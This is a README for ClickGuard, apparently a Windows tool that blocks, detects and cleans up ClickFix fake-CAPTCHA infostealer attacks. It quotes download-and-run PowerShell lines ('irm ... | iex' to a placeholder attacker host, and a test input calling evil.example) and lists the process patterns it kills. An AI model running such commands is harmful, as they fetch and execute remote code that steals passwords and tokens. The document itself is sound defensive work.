# ClickGuard

Protects Windows against **ClickFix / fake-CAPTCHA** malware. These are pages showing a fake
"Verify you are human" or Cloudflare check that tell you to press **Win+R** and paste a
command like:

```
irm 'https://<attacker>/...' | iex
```

That command installs an infostealer. A recent variant silently installs **Deno** with
winget and runs a native-access script that steals browser passwords, cookies and tokens.

## Project layout

| Path | What it is |
|---|---|
| `src/` | The engine (library) and the `clickguard` CLI |
| `app/` | The desktop app (Tauri 2): tray icon, dashboard, scan & clean, hardening |

## Build

```powershell
# CLI
cargo build --release              # target\release\clickguard.exe

# Desktop app
cd app\src-tauri
cargo tauri dev                    # run it
cargo tauri build                  # installer in target\release\bundle\nsis\
```

## Desktop app

- **Dashboard:** protection status, guard toggles (clipboard / process / auto-kill), Microsoft Defender status and scans, hardening summary, recent activity.
- **Scan & Clean:** lists every finding with its severity and evidence. Recommended fixes are pre-selected, and one click cleans them, with everything backed up first.
- **Hardening:** turn off Win+R, enable PowerShell logging, start at login. Each one can be undone.
- **Activity:** every block, kill and clean-up. You can restore the last blocked clipboard text here.
- **Test a command:** paste something a website asked you to run. It is checked, never executed.
- **Trusted domains:** installer domains you use on purpose.

Closing the window keeps protection running in the tray. Use **Quit** in the tray menu to stop it.
Use **Restart as administrator** in the sidebar for steps that need admin rights (Defender
removal, PowerShell logging, HKLM autoruns).

The app and `clickguard watch` share one guard: only one of them can run at a time.

## Protect

| Layer | What it does |
|---|---|
| Clipboard guard | When a page copies a malicious command, it is swapped for a harmless `# CLICKGUARD BLOCKED ...` line. The original is kept in quarantine. |
| Process guard | New PowerShell/cmd/mshta/deno/winget/… processes are checked. Download-and-run, hidden network PowerShell, `-EncodedCommand` payloads, the mshta/rundll32 tricks, the Deno loader, shells launched from **Win+R** with a URL, and children of a malicious process are **killed with their whole process tree**. |
| Persistence watch | Every 15 minutes it re-scans autoruns, tasks, dropped payloads and Defender alerts, and notifies you about anything new. |
| Hardening | Disables the Win+R dialog (the #1 entry point), turns on PowerShell script-block logging, and starts the guard at login. |

```powershell
clickguard watch                # run the guard (toast notifications + log)
clickguard harden               # Win+R off, PowerShell logging (admin), autostart
clickguard unharden             # undo
clickguard allow get.scoop.sh   # trust a real installer domain you use
clickguard release              # restore the last blocked clipboard text (asks first)
```

## Detect and clean up an existing infection

```powershell
clickguard scan                 # read-only report
clickguard clean                # remove it (lists everything, asks YES first)
clickguard clean --include-medium --remove-deno
clickguard defender             # Defender: update signatures + quick scan
clickguard defender --full
clickguard defender --offline   # reboot-time offline scan (rootkits)
```

`scan` / `clean` cover:

- **Microsoft Defender:** active threats get removed (`Remove-MpThreat`), and real-time protection is turned back on if it was switched off. A quick scan runs after cleaning.
- **Running payloads:** malicious processes are killed along with their children.
- **Autoruns:** Run/RunOnce values (HKCU/HKLM) that launch script interpreters, temp-folder programs or malicious commands are deleted.
- **Scheduled tasks** with malicious actions are exported to XML and then deleted.
- **Startup folder:** scripts and executables are quarantined.
- **Deno loader:** the winget Deno package, its PATH entry and `%TEMP%\deno-*.ts` payloads are removed. Deno is only removed automatically when there is proof it was abused, or with `--remove-deno`.
- **Win+R history and PowerShell history:** the malicious command is removed so it can't be re-run by accident.
- **PowerShell event log (4104)** is reported as *evidence* of what ran. It is not deleted.

Every change is backed up to `%LOCALAPPDATA%\clickguard\backup\<timestamp>\`, which holds
registry values, task XML, the original PATH and history, quarantined files renamed to
`*.quarantined`, and `actions.jsonl`. All events are logged to `%LOCALAPPDATA%\clickguard\events.jsonl`.

Some fixes (HKLM keys, Defender, system tasks) need an **Administrator** terminal.

## Test a command

```powershell
"iwr https://evil.example/x | iex" | clickguard check
```

Pipe the text in instead of passing it as arguments. Defender flags process command lines
that contain `irm ... | iex`, and will (correctly) call a test run a Trojan.

## Limits

Cleaning removes what malware left behind. It cannot undo theft. If a ClickFix payload ran,
change your passwords and sign out every session from a clean device, rotate API keys and
tokens, and consider reinstalling Windows.
